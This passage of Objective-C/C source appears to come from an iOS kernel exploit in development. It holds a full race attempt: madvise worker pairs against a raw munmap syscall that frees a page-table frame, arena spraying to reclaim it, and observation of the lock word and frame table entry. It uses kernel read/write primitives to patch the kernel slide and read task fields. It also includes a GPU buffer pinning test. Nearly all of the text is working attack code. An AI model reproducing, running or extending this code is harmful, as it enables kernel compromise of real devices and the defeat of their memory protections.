                                marker[0] = 0x5a;
                                uint64_t mpte = 0;
                                if (fl_krw_probe_page_pa((uint64_t)marker,
                                                         &markerPa, NULL) &&
                                    fl_krw_pte_for_va((uint64_t)marker,
                                                      &mpte, NULL)) {
                                    markerPte = mpte;
                                    patPte = (mpte & ~FL_KRW_TABLE_MASK) |
                                             (markerPa & FL_KRW_TABLE_MASK);
                                }
                            }
                            atomic_store_explicit(&gFL_ReclaimPte, patPte,
                                                  memory_order_release);
                            fl_log("v1.11 reclaim pattern: marker=%p pa=0x%llx "
                                   "pte=0x%llx pat=0x%llx",
                                   marker == MAP_FAILED ? NULL : marker,
                                   (unsigned long long)markerPa,
                                   (unsigned long long)markerPte,
                                   (unsigned long long)patPte);
                            struct fl_reclaim_ctx rctx;
                            memset(&rctx, 0, sizeof(rctx));
                            rctx.base = (arena != MAP_FAILED) ? arena : NULL;
                            rctx.npages = sprayN;
                            rctx.pg = pg;
                            rctx.twig_pages = (2u * 1024u * 1024u) / pg;
                            pthread_t rthr;
                            bool rstarted = rctx.base &&
                                pthread_create(&rthr, NULL,
                                    fl_reclaim_worker, &rctx) == 0;
                            atomic_store(&gFL_Stop, 0);
                            struct fl_barrier dbar[PAIRS];
                            struct fl_dual_ctx ca[PAIRS], cb[PAIRS];
                            pthread_t tda[PAIRS], tdb[PAIRS];
                            bool d1[PAIRS], d2[PAIRS];
                            int nstarted = 0;
                            for (int pi = 0; pi < PAIRS; pi++) {
                                fl_barrier_init(&dbar[pi], 2);
                                size_t offa = (size_t)pi * 2 * RACE_ALIASES * pg;
                                ca[pi] = (struct fl_dual_ctx){ abase, offa,
                                    &dbar[pi], 100000, 0, 0, 0, RACE_ALIASES };
                                cb[pi] = (struct fl_dual_ctx){ abase,
                                    offa + RACE_ALIASES * pg,
                                    &dbar[pi], 100000, 0, 0, 0, RACE_ALIASES };
                                d1[pi] = pthread_create(&tda[pi], NULL,
                                    fl_dual_madv_worker, &ca[pi]) == 0;
                                d2[pi] = pthread_create(&tdb[pi], NULL,
                                    fl_dual_madv_worker, &cb[pi]) == 0;
                                if (d1[pi]) nstarted++;
                                if (d2[pi]) nstarted++;
                            }
                            fl_race_obs_t obs;
                            memset(&obs, 0, sizeof(obs));
                            atomic_store(&obs.pa, la);
                            atomic_store(&obs.midPa, ma);
                            atomic_store(&obs.rootPa, ra);
                            pthread_t othr;
                            bool ostarted = pthread_create(&othr, NULL,
                                                fl_race_observer, &obs) == 0;
                            fl_sr_once_ctx_t sro;
                            memset(&sro, 0, sizeof(sro));
                            pthread_t srothr;
                            bool srostarted = srPatched &&
                                pthread_create(&srothr, NULL,
                                               fl_sr_once_worker, &sro) == 0;
                            {
                                char tr[128];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d-threads=%d sro=%d",
                                    attempt, nstarted, srostarted ? 1 : 0);
                                fl_stage_trace_write(tr);
                            }
                            {
                                NSString *docs = NSSearchPathForDirectoriesInDomains(
                                    NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
                                if (docs.length && gFL_RawMsgFd < 0) {
                                    NSString *rp = [docs stringByAppendingPathComponent:
                                        @"raw-trace.txt"];
                                    gFL_RawMsgFd = open(rp.fileSystemRepresentation,
                                        O_WRONLY | O_CREAT | O_TRUNC | O_APPEND, 0600);
                                    if (gFL_RawMsgFd >= 0)
                                        FL_RAW_MSG("RAW_OPEN\n");
                                }
                            }
                            // Stop the observer before polling so only this
                            // thread touches KRW during the trigger.
                            atomic_store_explicit(&obs.stop, 1,
                                                  memory_order_release);
                            if (ostarted) {
                                pthread_join(othr, NULL);
                                ostarted = false;
                            }
                            uint16_t seen = 0;
                            uint64_t caughtLo = 0;
                            long triggerMrc = 0;
                            bool fastTriggered = false;
                            if (nstarted == PAIRS * 2) {
                                for (int p = 0; p < 2000000; p++) {
                                    uint64_t lo = 0;
                                    if (!fl_krw_fte_raw(la, &lo, NULL)) break;
                                    uint16_t w = (uint16_t)(lo & 0xffff);
                                    if (w > bestLock) bestLock = w;
                                    if (w & 0xff00) {
                                        seen = w;
                                        caughtLo = lo;
                                        // Start reclaim allocation immediately
                                        // alongside the raw munmap.
                                        if (rstarted)
                                            atomic_store_explicit(&rctx.go, 1,
                                                                  memory_order_release);
                                        // Fire raw munmap immediately after
                                        // observing the high-byte lock.
                                        triggerMrc = fl_raw_syscall3(73,
                                            (long)abase, (long)raceBytes, 0);
                                        fastTriggered = true;
                                        atomic_store_explicit(&gFL_Stop, 1,
                                                              memory_order_release);
                                        break;
                                    }
                                }
                            }
                            if (fastTriggered) {
                                // v1.11 reclaim race: the reclaim worker was
                                // already faulting arena pages while munmap was
                                // freeing the leaf-table frame. Wait for it to
                                // finish, then read the target FTE and find
                                // which arena page (if any) took la.
                                unsigned long waitTicks = 0;
                                while (!atomic_load_explicit(&rctx.done,
                                           memory_order_acquire) &&
                                       waitTicks < 240000000ULL) {
                                    __asm__ volatile("yield");
                                    waitTicks++;
                                }
                                bool rdone = atomic_load_explicit(&rctx.done,
                                                                  memory_order_acquire);
                                uint64_t recLo = 0, recHi = 0;
                                bool recOk = fl_krw_fte_raw(la, &recLo, &recHi);
                                long foundSlot = -1;
                                bool recFound = false;
                                if (rstarted && rctx.base && recOk &&
                                    recHi != 0) {
                                    for (size_t i = 0; i < sprayN && i < 512; i++) {
                                        if (rctx.twig_pages &&
                                            (i % rctx.twig_pages) == 0)
                                            continue;
                                        uint64_t pa = 0;
                                        if (fl_krw_probe_page_pa(
                                                (uint64_t)(arena + i * pg),
                                                &pa, NULL) && pa == la) {
                                            foundSlot = (long)i;
                                            recFound = true;
                                            break;
                                        }
                                    }
                                }
                                uint64_t pageWord0 = 0, pageWord1 = 0,
                                         pageWord2 = 0, pageWord3 = 0;
                                if (recFound && foundSlot >= 0) {
                                    volatile uint64_t *pw = (volatile uint64_t *)
                                        (arena + (size_t)foundSlot * pg);
                                    pageWord0 = pw[0];
                                    pageWord1 = pw[1];
                                    pageWord2 = pw[2];
                                    pageWord3 = pw[3];
                                }
                                // v1.11: wait ~100us and re-read the FTE to see
                                // whether a stale in-flight SPTM op retypes or
                                // updates the reclaimed frame after reclaim.
                                uint64_t dly1 = fl_cntvct();
                                while (fl_cntvct() - dly1 < 2400ULL) {
                                    __asm__ volatile("yield");
                                }
                                uint64_t rec2Lo = 0, rec2Hi = 0;
                                bool rec2Ok = fl_krw_fte_raw(la, &rec2Lo, &rec2Hi);
                                // Suspend the carrier as soon as the oracle is
                                // captured.
                                int susTrigger = krw_suspend();
                                uint64_t patVal = atomic_load_explicit(
                                    &gFL_ReclaimPte, memory_order_acquire);
                                unsigned long diff1Count = 0;
                                long diff1Off = -1;
                                uint64_t diff1Val = 0;
                                if (recFound && foundSlot >= 0) {
                                    volatile uint64_t *pw = (volatile uint64_t *)
                                        (arena + (size_t)foundSlot * pg);
                                    size_t nq = pg / sizeof(uint64_t);
                                    for (size_t q = 0; q < nq; q++) {
                                        uint64_t v = pw[q];
                                        if (patVal ? (v != patVal) : (v != 0)) {
                                            diff1Count++;
                                            if (diff1Off < 0) {
                                                diff1Off = (long)q;
                                                diff1Val = v;
                                            }
                                        }
                                    }
                                }
                                uint64_t dly2 = fl_cntvct();
                                while (fl_cntvct() - dly2 < 24000ULL) {
                                    __asm__ volatile("yield");
                                }
                                unsigned long diff2Count = 0;
                                long diff2Off = -1;
                                uint64_t diff2Val = 0;
                                if (recFound && foundSlot >= 0) {
                                    volatile uint64_t *pw = (volatile uint64_t *)
                                        (arena + (size_t)foundSlot * pg);
                                    size_t nq = pg / sizeof(uint64_t);
                                    for (size_t q = 0; q < nq; q++) {
                                        uint64_t v = pw[q];
                                        if (patVal ? (v != patVal) : (v != 0)) {
                                            diff2Count++;
                                            if (diff2Off < 0) {
                                                diff2Off = (long)q;
                                                diff2Val = v;
                                            }
                                        }
                                    }
                                }
                                FL_RAW_MSG("FAST_TRIGGER\n");
                                fl_raw_kv("caught_seen=", (uint64_t)seen);
                                fl_raw_kv("caught_fte_lo=", caughtLo);
                                fl_raw_kv("trigger_munmap_rc=",
                                          (uint64_t)(int64_t)triggerMrc);
                                fl_raw_kv("reclaim_started=", rstarted ? 1 : 0);
                                fl_raw_kv("reclaim_done=", rdone ? 1 : 0);
                                fl_raw_kv("reclaim_faulted=",
                                    (uint64_t)atomic_load(&rctx.faulted));
                                fl_raw_kv("reclaim_fte_ok=", recOk ? 1 : 0);
                                fl_raw_kv("reclaim_fte_lo=", recLo);
                                fl_raw_kv("reclaim_fte_hi=", recHi);
                                fl_raw_kv("reclaim_type=", (recLo >> 16) & 0xff);
                                fl_raw_kv("reclaim_lock=", recLo & 0xffff);
                                fl_raw_kv("reclaim_found=", recFound ? 1 : 0);
                                fl_raw_kv("reclaim_slot=",
                                          (uint64_t)(int64_t)foundSlot);
                                fl_raw_kv("reclaim_w0=", pageWord0);
                                fl_raw_kv("reclaim_w1=", pageWord1);
                                fl_raw_kv("reclaim_w2=", pageWord2);
                                fl_raw_kv("reclaim_w3=", pageWord3);
                                fl_raw_kv("reclaim2_ok=", rec2Ok ? 1 : 0);
                                fl_raw_kv("reclaim2_lo=", rec2Lo);
                                fl_raw_kv("reclaim2_hi=", rec2Hi);
                                fl_raw_kv("reclaim2_type=", (rec2Lo >> 16) & 0xff);
                                fl_raw_kv("reclaim2_lock=", rec2Lo & 0xffff);
                                fl_raw_kv("pat_pte=", patVal);
                                fl_raw_kv("diff1_count=", diff1Count);
                                fl_raw_kv("diff1_off=", (uint64_t)(int64_t)diff1Off);
                                fl_raw_kv("diff1_val=", diff1Val);
                                fl_raw_kv("diff2_count=", diff2Count);
                                fl_raw_kv("diff2_off=", (uint64_t)(int64_t)diff2Off);
                                fl_raw_kv("diff2_val=", diff2Val);
                                fl_raw_kv("suspend_rc=",
                                          (uint64_t)(int64_t)susTrigger);
                                fl_raw_sync();
                                FL_RAW_MSG("TRIGGER_COMPLETE\n");
                                fl_raw_sync();
                                fl_log("v1.11 RECLAIM: caught=0x%04x "
                                       "munmap_rc=%ld faulted=%lu fte=0x%016llx "
                                       "type=0x%02x lock=0x%04x found=%d slot=%ld "
                                       "w0=0x%llx suspend=%d",
                                       seen, triggerMrc,
                                       atomic_load(&rctx.faulted),
                                       (unsigned long long)recLo,
                                       (unsigned)((recLo >> 16) & 0xff),
                                       (unsigned)(recLo & 0xffff),
                                       recFound ? 1 : 0, foundSlot,
                                       (unsigned long long)pageWord0,
                                       susTrigger);
                                fl_stage_trace_write("stage=v1.11-reclaim-complete");
                                for (;;) __asm__ volatile("yield");
                            }
                            {
                                char tr[128];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d poll-seen=0x%04x best=0x%04x",
                                    attempt, seen, bestLock);
                                fl_stage_trace_write(tr);
                            }
                            if (seen) {
                                char tr[160];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d caught=0x%04x",
                                    attempt, seen);
                                fl_stage_trace_write(tr);
                                fl_log("v1.11 race: attempt=%d caught lock=0x%04x -> munmap",
                                       attempt, seen);
                            } else {
                                fl_log("v1.11 race: attempt=%d maxLock=0x%04x no window",
                                       attempt, bestLock);
                            }
                            bool reentryParked = false;
                            if (srostarted) {
                                if (gFL_RawMsgFd < 0) {
                                    NSString *docs = NSSearchPathForDirectoriesInDomains(
                                        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
                                    if (docs.length) {
                                        NSString *rp = [docs stringByAppendingPathComponent:
                                            @"raw-trace.txt"];
                                        gFL_RawMsgFd = open(rp.fileSystemRepresentation,
                                            O_WRONLY | O_CREAT | O_TRUNC | O_APPEND, 0600);
                                        if (gFL_RawMsgFd >= 0)
                                            FL_RAW_MSG("RAW_OPEN\n");
                                    }
                                }
                                // Stop and join the KRW observer while the
                                // shared region is still untouched.
                                atomic_store_explicit(&obs.stop, 1,
                                                      memory_order_release);
                                if (ostarted) {
                                    pthread_join(othr, NULL);
                                    ostarted = false;
                                }
                                // Hold the UIKit main thread in app-private code.
                                FL_RAW_MSG("HOLD_MAIN\n");
                                if (fl_app_hold_main_thread)
                                    fl_app_hold_main_thread();
                                FL_RAW_MSG("MAIN_HELD\n");
                                // Freeze the 16 madvise workers immediately
                                // after catching the 0x0100 high-byte lock.
                                int dualSusp = 0;
                                for (int pi = 0; pi < PAIRS; pi++) {
                                    if (d1[pi]) {
                                        mach_port_t mp = pthread_mach_thread_np(tda[pi]);
                                        if (mp && thread_suspend(mp) == KERN_SUCCESS)
                                            dualSusp++;
                                    }
                                    if (d2[pi]) {
                                        mach_port_t mp = pthread_mach_thread_np(tdb[pi]);
                                        if (mp && thread_suspend(mp) == KERN_SUCCESS)
                                            dualSusp++;
                                    }
                                }
                                FL_RAW_MSG("DUAL_SUSPENDED\n");
                                fl_raw_kv("dual_susp=", (uint64_t)dualSusp);
                                FL_RAW_MSG("WORKERS_PARKED\n");
                                fl_raw_kv("parked=", (uint64_t)dualSusp);
                                {
                                    uint64_t pl0 = 0, ph0 = 0;
                                    bool pok = fl_krw_fte_raw(la, &pl0, &ph0);
                                    fl_raw_kv("pre_fte_ok=", pok ? 1 : 0);
                                    fl_raw_kv("pre_lock=", pl0 & 0xffff);
                                    fl_log("v1.11 srreentry: dualSusp=%d "
                                           "leafLock=0x%04x fte=0x%016llx",
                                           dualSusp, (unsigned)(pl0 & 0xffff),
                                           (unsigned long long)pl0);
                                }
                                int susRc = krw_suspend();
                                fl_log("v1.11 srreentry: carrier suspend rc=%d",
                                       susRc);
                                FL_RAW_MSG(susRc == KRWStatusOK ?
                                           "SUSPEND_OK\n" : "SUSPEND_FAIL\n");
                                if (susRc != KRWStatusOK) {
                                    atomic_store_explicit(&sro.done, 1,
                                                          memory_order_release);
                                    fl_stage_trace_write(
                                        "stage=v1.11-suspend-failed");
                                } else {
                                fl_stage_trace_write(
                                    "stage=v1.11-srreentry-call");
                                // Wait until the sro helper published its port.
                                {
                                    uint64_t wt0 = fl_cntvct();
                                    while (!atomic_load_explicit(&sro.machPort,
                                               memory_order_acquire) &&
                                           fl_cntvct() - wt0 < 500000000ULL) {
                                        __asm__ volatile("yield");
                                    }
                                }
                                uint32_t selfPort =
                                    (uint32_t)pthread_mach_thread_np(pthread_self());
                                uint32_t sroPort = atomic_load_explicit(
                                    &sro.machPort, memory_order_acquire);
                                thread_act_array_t ths = NULL;
                                mach_msg_type_number_t nth = 0;
                                int allSusp = 0;
                                kern_return_t tkr = task_threads(
                                    mach_task_self(), &ths, &nth);
                                if (tkr == KERN_SUCCESS) {
                                    for (mach_msg_type_number_t ti = 0; ti < nth; ti++) {
                                        uint32_t tp = (uint32_t)ths[ti];
                                        if (!tp || tp == selfPort || tp == sroPort)
                                            continue;
                                        if (thread_suspend(ths[ti]) == KERN_SUCCESS)
                                            allSusp++;
                                    }
                                }
                                FL_RAW_MSG("ALL_THREADS_SUSPENDED\n");
                                fl_raw_kv("all_susp=", (uint64_t)allSusp);
                                fl_raw_kv("thread_count=", (uint64_t)nth);
                                atomic_store_explicit(&sro.go, 1,
                                                      memory_order_release);
                                if (gFL_RawMsgFd >= 0) FL_RAW_MSG("GO\n");
                                // Busy-wait in app-private code, not libc.
                                uint64_t t0 = fl_cntvct();
                                while (!atomic_load_explicit(&sro.done,
                                           memory_order_acquire) &&
                                       fl_cntvct() - t0 < 900000000ULL) {
                                    __asm__ volatile("yield");
                                }
                                bool sawDone = atomic_load_explicit(&sro.done,
                                                                    memory_order_acquire);
                                FL_RAW_MSG(sawDone ? "WAIT_DONE\n" : "WAIT_TIMEOUT\n");
                                fl_raw_kv("sro_rc=", (uint64_t)atomic_load(&sro.rc));
                                fl_raw_kv("sro_err=", (uint64_t)atomic_load(&sro.err));
                                fl_raw_kv("sro_start=", atomic_load(&sro.start));
                                if (!sawDone) {
                                    FL_RAW_MSG("TIMEOUT_PARK\n");
                                    for (;;) __asm__ volatile("yield");
                                }
                                // Keep the UIKit main thread parked in
                                // app-private code.  Returning to libdispatch
                                // after the reentry hits a libdispatch QoS
                                // state assertion, and shared-cache libc data
                                // fixups are gone, so do NOT touch libc/ObjC
                                // after this point.
                                FL_RAW_MSG("MAIN_HELD_FOREVER\n");
                                FL_RAW_MSG("PRE_MUNMAP_RAW\n");
                                long mrc = fl_raw_syscall3(73,
                                    (long)abase, (long)raceBytes, 0);
                                fl_raw_kv("munmap_rc=",
                                          (uint64_t)(int64_t)mrc);
                                FL_RAW_MSG("AFTER_MUNMAP_RAW\n");
                                FL_RAW_MSG("PARK_WORKER_FOREVER\n");
                                for (;;) __asm__ volatile("yield");
                                }
                            }
                            if (reentryParked) {
                                FL_RAW_MSG("BEFORE_PARK_WAIT\n");
                                atomic_store_explicit(&gFL_Stop, 1,
                                                      memory_order_release);
                                uint64_t t0 = fl_cntvct();
                                while (atomic_load_explicit(
                                           &gFL_ParkedThreads,
                                           memory_order_acquire) <
                                           (int)nstarted &&
                                       fl_cntvct() - t0 < 900000000ULL) {
                                    __asm__ volatile("yield");
                                }
                            }
                            if (reentryParked) FL_RAW_MSG("AFTER_PARK_WAIT\n");
                            bool workersParked = !reentryParked ||
                                atomic_load_explicit(&gFL_ParkedThreads,
                                    memory_order_acquire) >= nstarted;
                            FL_RAW_MSG("BEFORE_MUNMAP\n");
                            if (workersParked) munmap(abase, raceBytes);
                            FL_RAW_MSG("AFTER_MUNMAP\n");
                            if (reentryParked) {
                                FL_RAW_MSG("PRE_RESUME\n");
                                int resRc = krw_resume();
                                FL_RAW_MSG("POST_RESUME\n");
                                fl_raw_kv("resume_rc=",
                                          (uint64_t)(int64_t)resRc);
                                if (resRc == KRWStatusOK) {
                                    uint64_t llo2 = 0, lhi2 = 0;
                                    bool lok = fl_krw_fte_raw(la, &llo2, &lhi2);
                                    fl_raw_kv("fte_ok=", lok ? 1 : 0);
                                    fl_raw_kv("fte_lo=", llo2);
                                    fl_raw_kv("fte_hi=", lhi2);
                                    uint64_t rv2 = 0;
                                    uint32_t slideNow = 0;
                                    if (fl_krw_rd64(srSlideOff & ~7ULL, &rv2)) {
                                        slideNow = (srSlideOff & 4)
                                            ? (uint32_t)(rv2 >> 32)
                                            : (uint32_t)rv2;
                                    }
                                    fl_raw_kv("slide_now=", slideNow);
                                    uint8_t authNow = 0xff;
                                    (void)krw_kreadbuf(srTask + 0x41d,
                                                       &authNow, 1);
                                    fl_raw_kv("auth_now=", authNow);
                                    fl_log("v1.11 post-reentry: resume=0 fte=%d "
                                           "lo=0x%016llx hi=0x%016llx "
                                           "leafLock=0x%04x slide=0x%08x "
                                           "authNow=%u",
                                           lok ? 1 : 0,
                                           (unsigned long long)llo2,
                                           (unsigned long long)lhi2,
                                           (unsigned)(llo2 & 0xffff),
                                           slideNow, (unsigned)authNow);
                                    int sus2 = krw_suspend();
                                    FL_RAW_MSG(sus2 == KRWStatusOK ?
                                               "RESUSPEND_OK\n" :
                                               "RESUSPEND_FAIL\n");
                                }
                                FL_RAW_MSG("PARK_WORKER_FOREVER\n");
                                for (;;) __asm__ volatile("yield");
                            }
                            atomic_store(&gFL_Stop, 1);
                            {
                                char tr[96];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d-munmapped parked=%d",
                                    attempt, atomic_load(&gFL_ParkedThreads));
                                fl_stage_trace_write(tr);
                            }
                            int okSum=0, sigSum=0, errSum=0;
                            if (!reentryParked) {
                                for (int pi = 0; pi < PAIRS; pi++) {
                                    if (d1[pi]) pthread_join(tda[pi], NULL);
                                    if (d2[pi]) pthread_join(tdb[pi], NULL);
                                }
                            }
                            for (int pi = 0; pi < PAIRS; pi++) {
                                okSum += ca[pi].ok + cb[pi].ok;
                                sigSum += ca[pi].sigs + cb[pi].sigs;
                                errSum += ca[pi].err + cb[pi].err;
                            }
                            atomic_store(&gFL_Stop, 0);
                            atomic_store(&obs.stop, 1);
                            if (ostarted) pthread_join(othr, NULL);
                            fl_log("v1.11 race: attempt=%d workers=%d okSum=%d "
                                   "sigSum=%d errSum=%d obsSamples=%lu obsMax=0x%04x "
                                   "obsHigh=%lu obsOddHigh=%lu obsOddMax=0x%04x "
                                   "midMax=0x%04x midHigh=%lu rootMax=0x%04x rootHigh=%lu "
                                   "rootOddHigh=%lu midOddHigh=%lu "
                                   "sroStarted=%d sroDone=%d sroRc=%ld "
                                   "sroErr=%d sroStart=0x%llx",
                                   attempt, nstarted, okSum, sigSum, errSum,
                                   atomic_load(&obs.samples),
                                   atomic_load(&obs.max),
                                   atomic_load(&obs.high),
                                   atomic_load(&obs.oddHigh),
                                   atomic_load(&obs.oddHighMax),
                                   atomic_load(&obs.midMax),
                                   atomic_load(&obs.midHigh),
                                   atomic_load(&obs.rootMax),
                                   atomic_load(&obs.rootHigh),
                                   atomic_load(&obs.rootOddHigh),
                                   atomic_load(&obs.midOddHigh),
                                   srostarted ? 1 : 0,
                                   atomic_load(&sro.done),
                                   atomic_load(&sro.rc),
                                   atomic_load(&sro.err),
                                   (unsigned long long)atomic_load(&sro.start));
                            {
                                char tr[96];
                                snprintf(tr, sizeof(tr),
                                    "stage=v1.11-race-attempt=%d-done", attempt);
                                fl_stage_trace_write(tr);
                            }
                            if (seen) {
                                raced++;
                                // Inspect the leaf FTE after unmap.
                                uint64_t plo = 0, phi = 0;
                                (void)fl_krw_fte_raw(la, &plo, &phi);
                                fl_log("v1.11 race: attempt=%d caught=0x%04x "
                                       "leafFTE lo=0x%016llx type=0x%02x(%s) "
                                       "lock=0x%04x hi=0x%016llx",
                                       attempt, seen,
                                       (unsigned long long)plo,
                                       (unsigned)((plo >> 16) & 0xff),
                                       fl_fte_type_name((uint8_t)((plo >> 16) & 0xff)),
                                       (unsigned)(plo & 0xffff),
                                       (unsigned long long)phi);
                                // Fault pre-created arena pages immediately:
                                // no new leaf tables / page-table frames are
                                // allocated after the race.
                                if (arena != MAP_FAILED) {
                                    size_t found = (size_t)-1;
                                    for (size_t i = 0; i < sprayN; i++) {
                                        volatile uint8_t av = arena[i * pg];
                                        (void)av;
                                        uint64_t pa = 0;
                                        if (fl_krw_probe_page_pa(
                                                (uint64_t)(arena + i * pg),
                                                &pa, NULL) && pa == la) {
                                            found = i;
                                            break;
                                        }
                                    }
                                    if (found != (size_t)-1) {
                                        reclaimedCount++;
                                        uint64_t *pw = (uint64_t *)(arena + found * pg);
                                        fl_log("v1.11 race: PREALLOC RECLAIMED leafPa=0x%llx slot=%zd words 0=0x%016llx 1=0x%016llx 2=0x%016llx",
                                               (unsigned long long)la,
                                               (ssize_t)found,
                                               (unsigned long long)pw[0],
                                               (unsigned long long)pw[1],
                                               (unsigned long long)pw[2]);
                                        for (int w = 0; w < 100; w++) {
                                            usleep(100);
                                            uint64_t v0 = pw[0], v1 = pw[1], v2 = pw[2];
                                            if (v0 || v1 || v2) {
                                                fl_log("v1.11 race: STALE WRITE w=%d words 0=0x%016llx 1=0x%016llx 2=0x%016llx",
                                                       w, (unsigned long long)v0,
                                                       (unsigned long long)v1,
                                                       (unsigned long long)v2);
                                                break;
                                            }
                                        }
                                    } else if (attempt < 4) {
                                        fl_log("v1.11 race: attempt=%d arena miss leafPa=0x%llx",
                                               attempt, (unsigned long long)la);
                                    }
                                    munmap(arena, arenaSize);
                                    arena = (uint8_t *)MAP_FAILED;
                                }
                            }
                            if (arena != MAP_FAILED)
                                munmap(arena, arenaSize);
                            munmap(ares, raceReserve);
                            if (reentryParked) break;
                        }
                        if (srPatched && srSlideOff) {
                            (void)krw_kwritebuf(srSlideOff, &srOrigSlide,
                                                sizeof(srOrigSlide));
                            fl_log("v1.11 srreentry: restored slide=0x%08x",
                                   srOrigSlide);
                        }
                        if (rfd >= 0) {
                            close(rfd);
                            unlink(rpath.fileSystemRepresentation);
                        }
                        uint64_t llo = 0, lhi = 0;
                        (void)fl_krw_fte_raw(la0, &llo, &lhi);
                        fl_log("v1.11 race: attempts=%d raced=%d reclaimed=%d "
                               "bestLock=0x%04x finalLeafLock=0x%04x",
                               attemptsRun, raced, reclaimedCount, bestLock,
                               (unsigned)(llo & 0xffff));
                    }
                }
            }
            if (fda >= 0) { close(fda); unlink(pa.fileSystemRepresentation); }
            if (fdb >= 0) { close(fdb); unlink(pb.fileSystemRepresentation); }
            munmap(dres, dpReserve);
        } else {
            fl_log("v1.11 lockword dual: reserve mmap failed errno=%d", errno);
        }
    }

    // ---- A2b. Held GPU pin in_flight_ops accumulation test ----
    fl_stage_trace_write("stage=v1.11-gpupin-start");
    if (gMTLDevice && gFLGMMU) {
        enum { GPUN = 128 };
        const size_t gtotal = (size_t)GPUN * pg;
        uint8_t *gres = mmap(NULL, gtotal, PROT_NONE,
                             MAP_PRIVATE | MAP_ANON, -1, 0);
        if (gres != MAP_FAILED) {
            NSString *gpath = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-lw-gpualias"];
            int gfd = open(gpath.fileSystemRepresentation,
                           O_RDWR | O_CREAT | O_TRUNC, 0600);
            if (gfd >= 0) {
                uint8_t *gbuf = calloc(1, pg);
                if (gbuf) {
                    for (size_t i = 0; i < pg; i += 4096)
                        gbuf[i] = (uint8_t)(0x50 + (i >> 12));
                    (void)pwrite(gfd, gbuf, pg, 0);
                    free(gbuf);
                }
                int gmapped = 0, gerr = 0;
                for (int i = 0; i < GPUN; i++) {
                    void *r = mmap(gres + (size_t)i * pg, pg,
                                   PROT_READ | PROT_WRITE,
                                   MAP_SHARED | MAP_FIXED, gfd, 0);
                    if (r == MAP_FAILED) { gerr = errno; break; }
                    gmapped++;
                }
                fl_log("v1.11 lockword gpupin: mapped=%d/%d err=%d base=%p",
                       gmapped, GPUN, gerr, gres);
                if (gmapped == GPUN) {
                    for (int i = 0; i < GPUN; i++)
                        gres[(size_t)i * pg] = (uint8_t)i;
                    uint64_t gpa0 = 0, gleaf0 = 0;
                    if (fl_krw_probe_page_pa((uint64_t)gres, &gpa0, &gleaf0)) {
                        uint64_t glo = 0, ghi = 0;
                        (void)fl_krw_fte_raw(gpa0, &glo, &ghi);
                        fl_log("v1.11 lockword gpupin: before pa=0x%llx "
                               "type=0x%02x(%s) lock=0x%04x hi=0x%016llx",
                               (unsigned long long)gpa0,
                               (unsigned)((glo >> 16) & 0xff),
                               fl_fte_type_name((uint8_t)((glo >> 16) & 0xff)),
                               (unsigned)(glo & 0xffff),
                               (unsigned long long)ghi);
                        @autoreleasepool {
                            NSMutableArray *bufs = [NSMutableArray arrayWithCapacity:GPUN];
                            for (int i = 0; i < GPUN; i++) {
                                uint8_t *vp = gres + (size_t)i * pg;
                                id<MTLBuffer> b =
                                    [gMTLDevice newBufferWithBytesNoCopy:vp
                                                                  length:pg
                                                                 options:MTLResourceStorageModeShared
                                                             deallocator:^(void *q, NSUInteger l) {
                                    (void)q; (void)l;
                                }];
                                if (!b) {
                                    fl_log("v1.11 lockword gpupin: newBuffer nil at %d", i);
                                    break;
                                }
                                [bufs addObject:b];
                                if (((i + 1) % 16) == 0) {
                                    uint64_t lo = 0, hi = 0;
                                    (void)fl_krw_fte_raw(gpa0, &lo, &hi);
                                    fl_log("v1.11 lockword gpupin: create=%d lock=0x%04x hi=0x%016llx",
                                           i + 1, (unsigned)(lo & 0xffff),
                                           (unsigned long long)hi);
                                }
                            }
                            fl_log("v1.11 lockword gpupin: created=%lu",
                                   (unsigned long)bufs.count);
                            int gprimed = 0;
                            for (NSUInteger i = 0; i < bufs.count; i++) {
                                id<MTLBuffer> b = bufs[i];
                                NSError *perr = nil;
                                if ([gFLGMMU legacyCopyFrom:b words:pg / 4
                                                       error:&perr])
                                    gprimed++;
                                if (((i + 1) % 16) == 0) {
                                    uint64_t lo = 0, hi = 0;
                                    (void)fl_krw_fte_raw(gpa0, &lo, &hi);
                                    fl_log("v1.11 lockword gpupin: primed=%lu ok=%d lock=0x%04x hi=0x%016llx",
                                           (unsigned long)(i + 1), gprimed,
                                           (unsigned)(lo & 0xffff),
                                           (unsigned long long)hi);
                                }
                            }
                            uint64_t hlo = 0, hhi = 0;
                            (void)fl_krw_fte_raw(gpa0, &hlo, &hhi);
                            fl_log("v1.11 lockword gpupin: held created=%lu primed=%d lock=0x%04x hi=0x%016llx",
                                   (unsigned long)bufs.count, gprimed,
                                   (unsigned)(hlo & 0xffff),
                                   (unsigned long long)hhi);
                            memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                            atomic_store(&gFL_Lw.dataPa, gpa0);
                            pthread_t gsthr;
                            bool gs = pthread_create(&gsthr, NULL,
                                                     fl_lw_sampler,
                                                     &gFL_Lw) == 0;
                            usleep(100000);
                            uint32_t glmax = atomic_load(&gFL_Lw.dataMax);
                            unsigned long glhigh = atomic_load(&gFL_Lw.dataHigh);
                            atomic_store(&gFL_Lw.stop, 1);
                            if (gs) pthread_join(gsthr, NULL);
                            fl_log("v1.11 lockword gpupin: sampled max=0x%04x high=%lu",
                                   glmax, glhigh);
                            bufs = nil;
                        }
                        for (int w = 0; w < 10; w++) {
                            usleep(100000);
                            uint64_t lo = 0, hi = 0;
                            (void)fl_krw_fte_raw(gpa0, &lo, &hi);
                            if ((lo & 0xffff) == 0 || w == 9) {
                                fl_log("v1.11 lockword gpupin: after release wait=%dms lock=0x%04x hi=0x%016llx",
                                       (w + 1) * 100, (unsigned)(lo & 0xffff),
                                       (unsigned long long)hi);
                                if ((lo & 0xffff) == 0) break;
                            }
                        }
                    }
                }
                close(gfd);
                unlink(gpath.fileSystemRepresentation);
            } else {
                fl_log("v1.11 lockword gpupin: temp open failed errno=%d", errno);
            }
            munmap(gres, gtotal);
        } else {
            fl_log("v1.11 lockword gpupin: reserve mmap failed errno=%d", errno);
        }
    } else {
        fl_log("v1.11 lockword gpupin: skipped mtl=%d gmmu=%d",
               gMTLDevice ? 1 : 0, gFLGMMU ? 1 : 0);
